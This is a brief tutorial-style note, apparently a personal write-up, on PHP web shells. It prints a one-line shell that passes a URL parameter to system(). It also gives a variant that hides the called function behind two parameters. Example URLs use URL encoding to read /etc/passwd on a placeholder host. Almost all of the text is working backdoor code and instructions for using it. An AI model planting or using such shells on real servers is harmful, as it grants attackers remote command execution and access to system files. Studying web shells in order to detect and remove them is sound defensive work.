PHP Web Shells allow users or attackers to gain access to a shell through their web browser via PHP pages.

Example PHP file would look like this:`<?php system($_GET['test']); ?>`

This would allow users to run commands through the browser by going to `http://test.com/example.php?test=cat%20%2Fetc%2Fpasswd`

There cannot be spaces in a URL and some characters like '/' are blocked so we can encode these characters to fit into a URL. I use https://www.urlencoder.org/ to easily encode my commands so they will work for the web shell.

If we wanted to run minimal letters we can create two variables in the php file so that we can insert two variables in the web shell.

Example PHP file:`<?php $joe=$_GET['test']; $eastman=$_GET['cmd']; $joe($eastman); ?>`

Example PHP minimal letter input `http://test.com/example.php?test=system&cmd=cat%20%2Fetc%2Fpasswd`
